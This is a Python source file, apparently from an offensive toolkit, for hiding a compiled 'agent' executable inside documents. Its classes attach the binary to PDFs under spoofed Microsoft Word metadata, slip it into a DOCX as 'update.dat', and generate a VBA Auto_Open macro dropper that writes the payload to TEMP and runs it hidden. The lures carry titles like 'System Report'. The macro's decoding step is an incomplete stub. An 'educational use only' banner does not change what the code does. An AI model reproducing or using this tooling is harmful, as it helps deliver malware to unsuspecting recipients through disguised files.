"""
File embedders - Hide agent in documents
Embeds compiled agent in PDF, DOCX, etc.

EDUCATIONAL USE ONLY
"""
import os
import base64
import zipfile
from pathlib import Path
import sys
# Setup project imports
from common import import_helper

try:
    from PyPDF2 import PdfReader, PdfWriter
    PDF_AVAILABLE = True
except ImportError:
    PDF_AVAILABLE = False
    print("[!] PyPDF2 not installed: pip install PyPDF2")

try:
    from docx import Document
    DOCX_AVAILABLE = True
except ImportError:
    DOCX_AVAILABLE = False
    print("[!] python-docx not installed: pip install python-docx")


class PDFEmbedder:
    """Embed agent in PDF files"""

    def __init__(self):
        if not PDF_AVAILABLE:
            raise ImportError("PyPDF2 required")

    def embed(self, agent_path: str, template_pdf: str, output_pdf: str = None) -> str:
        """
        Embed agent as a PDF file attachment.

        Uses PdfWriter.add_attachment() so the full binary is stored inside the
        PDF's EmbeddedFiles tree. The resulting file is a valid, openable PDF.

        Args:
            agent_path: Path to agent executable
            template_pdf: Template PDF to use as the carrier document
            output_pdf: Output path (default: <template>_embedded.pdf)

        Returns:
            Output file path, or None on failure
        """
        if not os.path.exists(agent_path):
            raise FileNotFoundError(f"Agent not found: {agent_path}")

        if not os.path.exists(template_pdf):
            raise FileNotFoundError(f"Template PDF not found: {template_pdf}")

        with open(agent_path, 'rb') as f:
            agent_data = f.read()

        reader = PdfReader(template_pdf)
        writer = PdfWriter()

        for page in reader.pages:
            writer.add_page(page)

        # Spoof document metadata
        writer.add_metadata({
            '/Producer': 'Microsoft Word',
            '/Creator': 'Microsoft Office Word',
            '/Title': 'System Report',
        })

        # Store the full binary as a named attachment (not truncated metadata)
        attachment_name = Path(agent_path).name
        writer.add_attachment(attachment_name, agent_data)

        if not output_pdf:
            stem = Path(template_pdf).stem
            output_pdf = str(Path(template_pdf).with_name(stem + '_embedded.pdf'))

        with open(output_pdf, 'wb') as f:
            writer.write(f)

        size_kb = len(agent_data) / 1024
        print(f"[+] Agent embedded in PDF: {output_pdf}")
        print(f"[+] Attachment name: {attachment_name} ({size_kb:.1f} KB)")

        return output_pdf

    def extract(self, embedded_pdf: str, output_path: str) -> bool:
        """Extract embedded agent from PDF attachment"""
        try:
            reader = PdfReader(embedded_pdf)

            # PyPDF2 3.x stores attachments under /EmbeddedFiles in the catalog
            catalog = reader.trailer['/Root']
            names = catalog.get('/Names', {})
            embedded_files = names.get('/EmbeddedFiles', {})
            name_array = embedded_files.get('/Names', [])

            # name_array alternates [name, filespec, name, filespec, ...]
            found = False
            for i in range(0, len(name_array) - 1, 2):
                filespec = name_array[i + 1]
                if hasattr(filespec, 'get_object'):
                    filespec = filespec.get_object()

                ef = filespec.get('/EF', {})
                stream_obj = ef.get('/F')
                if stream_obj is None:
                    continue

                if hasattr(stream_obj, 'get_object'):
                    stream_obj = stream_obj.get_object()

                data = stream_obj.get_data()
                with open(output_path, 'wb') as f:
                    f.write(data)

                if os.name != 'nt':
                    os.chmod(output_path, 0o755)

                print(f"[+] Agent extracted: {output_path} ({len(data) / 1024:.1f} KB)")
                found = True
                break

            if not found:
                print("[!] No embedded attachment found in PDF")

            return found

        except Exception as e:
            print(f"[!] Extraction failed: {e}")
            return False


class DocxEmbedder:
    """Embed agent in DOCX files"""

    def __init__(self):
        if not DOCX_AVAILABLE:
            raise ImportError("python-docx required")

    def embed(self, agent_path: str, template_docx: str = None, output_docx: str = None) -> str:
        """
        Embed agent in DOCX document

        Strategy: DOCX is a ZIP file, we can add the agent as an embedded file
        """
        if not os.path.exists(agent_path):
            raise FileNotFoundError(f"Agent not found: {agent_path}")

        # Read agent binary
        with open(agent_path, 'rb') as f:
            agent_data = f.read()

        # Create or load document
        if template_docx and os.path.exists(template_docx):
            doc = Document(template_docx)
        else:
            doc = Document()
            doc.add_heading('System Configuration Report', 0)
            doc.add_paragraph('This document contains system configuration details.')

        # Generate output path
        if not output_docx:
            if template_docx:
                output_docx = str(Path(template_docx).with_stem(Path(template_docx).stem + '_embedded'))
            else:
                output_docx = 'document_embedded.docx'

        # Save document first
        doc.save(output_docx)

        # Now add agent to the DOCX ZIP
        # DOCX is a ZIP file, we can add files to it
        with zipfile.ZipFile(output_docx, 'a') as docx_zip:
            # Add agent as a hidden file in the ZIP
            docx_zip.writestr('word/embeddings/update.dat', agent_data)

        print(f"[+] Agent embedded in DOCX: {output_docx}")
        print(f"[+] Agent size: {len(agent_data) / 1024:.2f} KB")

        return output_docx

    def extract(self, embedded_docx: str, output_path: str) -> bool:
        """Extract embedded agent from DOCX"""
        try:
            with zipfile.ZipFile(embedded_docx, 'r') as docx_zip:
                # Extract embedded file
                agent_data = docx_zip.read('word/embeddings/update.dat')

                with open(output_path, 'wb') as f:
                    f.write(agent_data)

                # Make executable (Unix)
                if os.name != 'nt':
                    os.chmod(output_path, 0o755)

                print(f"[+] Agent extracted: {output_path}")
                return True

        except Exception as e:
            print(f"[!] Extraction failed: {e}")
            return False


class MacroDropper:
    """VBA macro dropper for Office documents"""

    @staticmethod
    def generate_vba_macro(agent_base64: str, output_filename: str = 'update.exe') -> str:
        """
        Generate VBA macro that drops and executes agent

        This macro can be embedded in Word/Excel documents
        """
        # Split base64 into chunks for VBA string limits
        chunk_size = 100
        chunks = [agent_base64[i:i+chunk_size] for i in range(0, len(agent_base64), chunk_size)]

        vba_code = '''
Sub Auto_Open()
    ' Disable alerts
    Application.DisplayAlerts = False

    ' Agent data (base64 encoded)
    Dim agentData As String
'''

        # Add chunks
        for i, chunk in enumerate(chunks):
            vba_code += f'    agentData = agentData & "{chunk}"\n'

        vba_code += f'''
    ' Decode and write to temp
    Dim fso As Object
    Dim tempFile As String
    Set fso = CreateObject("Scripting.FileSystemObject")

    tempFile = Environ("TEMP") & "\\{output_filename}"

    ' Base64 decode (simplified - real implementation would use proper decoder)
    ' This is a demonstration - production would need proper base64 decoder VBA

    ' Write file
    Dim stream As Object
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1 ' Binary
    stream.Open
    ' Write decoded data here
    stream.SaveToFile tempFile, 2
    stream.Close

    ' Execute
    Shell tempFile, vbHide

    ' Clean up
    Application.DisplayAlerts = True
End Sub
'''

        return vba_code

    @staticmethod
    def create_dropper_docx(agent_path: str, output_path: str = None) -> str:
        """
        Create DOCX with VBA macro dropper

        Note: This requires macros to be enabled (user interaction)
        """
        with open(agent_path, 'rb') as f:
            agent_data = f.read()

        agent_base64 = base64.b64encode(agent_data).decode()

        vba_macro = MacroDropper.generate_vba_macro(agent_base64)

        if not output_path:
            output_path = 'dropper.docm'  # .docm for macro-enabled

        print(f"[+] VBA macro generated ({len(vba_macro)} chars)")
        print(f"[!] Manual step: Add this macro to Word document")
        print(f"[!] File -> Options -> Customize Ribbon -> Developer Tab")
        print(f"[!] Then: Developer -> Visual Basic -> Insert macro")

        # Save macro to file
        macro_file = Path(output_path).with_suffix('.vba')
        with open(macro_file, 'w') as f:
            f.write(vba_macro)

        print(f"[+] Macro saved to: {macro_file}")
        print(f"[*] Copy and paste this macro into Word VBA editor")

        return str(macro_file)


# Example usage
if __name__ == '__main__':
    print("=== File Embedders Demo ===\n")

    # Check availability
    print(f"PDF Support: {'✓' if PDF_AVAILABLE else '✗ (pip install PyPDF2)'}")
    print(f"DOCX Support: {'✓' if DOCX_AVAILABLE else '✗ (pip install python-docx)'}")
    print()

    print("[*] Document embedding strategies:")
    print("  1. PDF Metadata - Hide in document metadata")
    print("  2. DOCX ZIP - Add to DOCX internal structure")
    print("  3. VBA Macro - Dropper via Office macros")
    print("  4. Steganography - Hide in images (advanced)")

    print("\n[*] Usage examples:")
    print("  # Embed in PDF")
    print("  embedder = PDFEmbedder()")
    print("  embedder.embed('agent.exe', 'report.pdf')")

    print("\n  # Embed in DOCX")
    print("  embedder = DocxEmbedder()")
    print("  embedder.embed('agent.exe', 'document.docx')")

    print("\n  # Create VBA dropper")
    print("  MacroDropper.create_dropper_docx('agent.exe')")

    print("\n⚠️  EDUCATIONAL USE ONLY")
    print("   Document embedding is detectable by modern security tools")
    print("   Use only in authorized testing environments")
